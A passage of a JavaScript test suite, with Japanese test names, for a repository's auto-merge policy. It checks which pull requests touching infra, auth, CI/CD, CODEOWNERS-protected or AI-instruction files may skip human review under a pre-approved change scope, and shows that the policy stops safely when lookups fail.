  assert.equal(digest({ extraPatterns: "^dev-standards$" }).manualReview, true, "参照側が足したパス");
});

// ---- dev-standards#2726: 着手前に承認した変更範囲の内側なら、影響の大きいパスの免除 ----
const { isFixedManualPath, parseCodeowners } = require("./approvedScope");

const scopeOf = (paths, extra = {}) => ({ approved: true, paths, issues: [2726], ...extra });
const owners = parseCodeowners("/.github/workflows/ @bamiyanapp\n/CLAUDE.md @bamiyanapp\n/.claude/ @bamiyanapp\n");

test("承認範囲: 範囲の内側の、影響の大きいパス（infra/）は、自動マージの対象になる", () => {
  const result = evaluate({ files: ["infra/serverless.yml", "infra/cf/a.yml"], approvedScope: scopeOf(["infra/"]), codeowners: owners });
  assert.equal(result.manualReview, false);
  assert.deepEqual(result.exemptedFiles, ["infra/serverless.yml", "infra/cf/a.yml"]);
});

test("承認範囲: 承認が無い（null）・承認されていない範囲は、今までどおり止まる", () => {
  assert.equal(evaluate({ files: ["infra/serverless.yml"], approvedScope: null }).manualReview, true);
  assert.equal(evaluate({ files: ["infra/serverless.yml"], approvedScope: { approved: false, paths: ["infra/"] } }).manualReview, true);
  assert.equal(evaluate({ files: ["infra/serverless.yml"] }).manualReview, true);
});

test("承認範囲: 範囲の外のファイルが1つでもあれば、承認を適用せず、外のファイルを理由に書く", () => {
  const result = evaluate({ files: ["infra/a.yml", "frontend/src/App.jsx"], approvedScope: scopeOf(["infra/"]), codeowners: owners });
  assert.equal(result.manualReview, true);
  assert.match(result.reasons.join("\n"), /インフラ/);
  assert.match(result.reasons.join("\n"), /承認済みの変更範囲の外.*frontend\/src\/App\.jsx/);
});

test("承認範囲: 範囲の外のファイルだけでは、理由を足さない（影響の大きい変更が無ければ、元から通る）", () => {
  const result = evaluate({ files: ["docs/a.md"], approvedScope: scopeOf(["infra/"]), codeowners: owners });
  assert.deepEqual(result, { manualReview: false, reasons: [] });
});

test("承認範囲: 移動元のパスが範囲の外なら、承認を適用しない", () => {
  const result = evaluate({ files: ["infra/a.yml", "other/moved-from.yml"], approvedScope: scopeOf(["infra/"]), codeowners: owners });
  assert.equal(result.manualReview, true);
});

test("承認範囲: 自動マージの判定そのもの（固定）は、範囲の内側でも止まる", () => {
  for (const file of [".github/actions/lib/autoMergePolicy.js", ".github/actions/merge-pr/action.yml", ".github/workflows/reusable-ci.yml", ".github/CODEOWNERS"]) {
    assert.equal(isFixedManualPath(file), true);
    const result = evaluate({ files: [file], approvedScope: scopeOf([".github/"]), codeowners: [] });
    assert.equal(result.manualReview, true, `${file} は、範囲の内側でも、人の確認`);
  }
});

test("承認範囲: CODEOWNERSが守るパスは、範囲の内側でも、免除しない（GitHubの設定が止めるため）", () => {
  for (const file of [".github/workflows/deploy.yml", "CLAUDE.md", ".claude/skills/a/SKILL.md"]) {
    const result = evaluate({ files: [file], approvedScope: scopeOf([".github/", "CLAUDE.md", ".claude/"]), codeowners: owners });
    assert.equal(result.manualReview, true, `${file} は、CODEOWNERSが守る`);
  }
});

test("承認範囲: 免除の対象のファイルと、CODEOWNERSが守るファイルが混じれば、後者で止まる", () => {
  const result = evaluate({
    files: ["infra/a.yml", ".github/workflows/deploy.yml"],
    approvedScope: scopeOf(["infra/", ".github/workflows/"]),
    codeowners: owners,
  });
  assert.equal(result.manualReview, true);
  assert.match(result.reasons.join("\n"), /CI\/CD.*deploy\.yml/);
  assert.doesNotMatch(result.reasons.join("\n"), /インフラ/);
});

test("承認範囲: 参照側が足した、人の確認を残すパスは、範囲の内側でも免除しない", () => {
  const result = evaluate({ files: ["src/billing/charge.js"], approvedScope: scopeOf(["src/billing/"]), codeowners: [], extraPatterns: "^src/billing/" });
  assert.equal(result.manualReview, true);
  assert.match(result.reasons.join("\n"), /参照側が指定したパス/);
});

test("承認範囲: risk: high・許可リストに無い作成者は、範囲の内側でも止まる", () => {
  const files = ["infra/a.yml"];
  const approvedScope = scopeOf(["infra/"]);
  assert.equal(evaluate({ files, approvedScope, codeowners: [], labels: ["risk: high"] }).manualReview, true);
  assert.equal(evaluate({ files, approvedScope, codeowners: [], author: "stranger" }).manualReview, true);
});

test("承認範囲: CODEOWNERSを読めなかったとき（codeowners が null）は、安全側に倒して、免除しない", () => {
  const result = evaluate({ files: ["infra/a.yml"], approvedScope: scopeOf(["infra/"]), codeowners: null });
  assert.equal(result.manualReview, true);
});

test("承認範囲: 認証・DB移行も、範囲の内側なら免除する。CI/CDは、CODEOWNERSに載っていなければ免除する", () => {
  assert.equal(evaluate({ files: ["backend/auth/login.js"], approvedScope: scopeOf(["backend/auth/"]), codeowners: [] }).manualReview, false);
  assert.equal(evaluate({ files: ["db/migrate/001.sql"], approvedScope: scopeOf(["db/migrate/"]), codeowners: [] }).manualReview, false);
  assert.equal(evaluate({ files: [".github/workflows/deploy.yml"], approvedScope: scopeOf([".github/workflows/deploy.yml"]), codeowners: [] }).manualReview, false);
});

// ---- checkAutoMergePolicy: 承認範囲の解決（resolveScope）と CODEOWNERS の取得（loadCodeowners）----
const infraPr = () => pr({ body: "Closes #2726" });
const infraFiles = () => fakeGithub({ files: [{ filename: "infra/serverless.yml" }, { filename: "infra/cf/a.yml" }] });
const approvedResolver = (paths = ["infra/"]) => async () => ({ approved: true, paths, issues: [2726] });
const noOwners = async () => [];

test("checkAutoMergePolicy: 承認範囲の内側なら、影響の大きいパスでも、自動マージの対象になる", async () => {
  const { github } = infraFiles();
  const result = await checkAutoMergePolicy({ github, context, pr: infraPr(), allowedAuthors, resolveScope: approvedResolver(), loadCodeowners: noOwners });
  assert.equal(result.manualReview, false);
  assert.deepEqual(result.exemptedFiles, ["infra/serverless.yml", "infra/cf/a.yml"]);
  assert.deepEqual(result.scopeIssues, [2726]);
});

test("checkAutoMergePolicy: 承認範囲の指定が無い（resolveScopeなし）なら、今までどおり止まる", async () => {
  const { github } = infraFiles();
  assert.equal((await checkAutoMergePolicy({ github, context, pr: infraPr(), allowedAuthors })).manualReview, true);
});

test("checkAutoMergePolicy: 影響の大きいパスが無いPRでは、承認範囲を、解決しない（APIを呼ばない）", async () => {
  const { github } = fakeGithub({ files: [{ filename: "docs/a.md" }] });
  let called = 0;
  const result = await checkAutoMergePolicy({ github, context, pr: infraPr(), allowedAuthors, resolveScope: async () => { called += 1; return null; }, loadCodeowners: noOwners });
  assert.equal(result.manualReview, false);
  assert.equal(called, 0);
});

test("checkAutoMergePolicy: 承認が無い・解決が失敗したときは、止まる。例外は投げない", async () => {
  const { github } = infraFiles();
  for (const resolveScope of [async () => ({ approved: false, paths: [], reasons: ["ラベルが無い"] }), async () => null, async () => { throw new Error("API失敗"); }]) {
    const result = await checkAutoMergePolicy({ github, context, pr: infraPr(), allowedAuthors, resolveScope, loadCodeowners: noOwners });
    assert.equal(result.manualReview, true);
  }
});

test("checkAutoMergePolicy: CODEOWNERSを取得できなかったときは、止まる（安全側）", async () => {
  const { github } = infraFiles();
  for (const loadCodeowners of [async () => null, async () => { throw new Error("500"); }]) {
    const result = await checkAutoMergePolicy({ github, context, pr: infraPr(), allowedAuthors, resolveScope: approvedResolver(), loadCodeowners });
    assert.equal(result.manualReview, true);
  }
});

test("checkAutoMergePolicy: 承認を適用できなかった理由を、人に見えるよう、理由へ添える", async () => {
  const { github } = infraFiles();
  const result = await checkAutoMergePolicy({
    github, context, pr: infraPr(), allowedAuthors, loadCodeowners: noOwners,
    resolveScope: async () => ({ approved: false, paths: [], reasons: ["#2726: 承認ラベルがありません"] }),
  });
  assert.match(result.reasons.join("\n"), /承認範囲を適用できません.*#2726: 承認ラベルがありません/);
});

test("checkAutoMergePolicy: 変更ファイルが多く全てを見られないときは、承認範囲があっても止まる", async () => {
  const { github } = infraFiles();
  const result = await checkAutoMergePolicy({
    github, context, pr: { ...infraPr(), changed_files: 3500 }, allowedAuthors, resolveScope: approvedResolver(), loadCodeowners: noOwners,
  });
  assert.equal(result.manualReview, true);
  assert.match(result.reasons.join("\n"), /すべてを確認できません/);
});
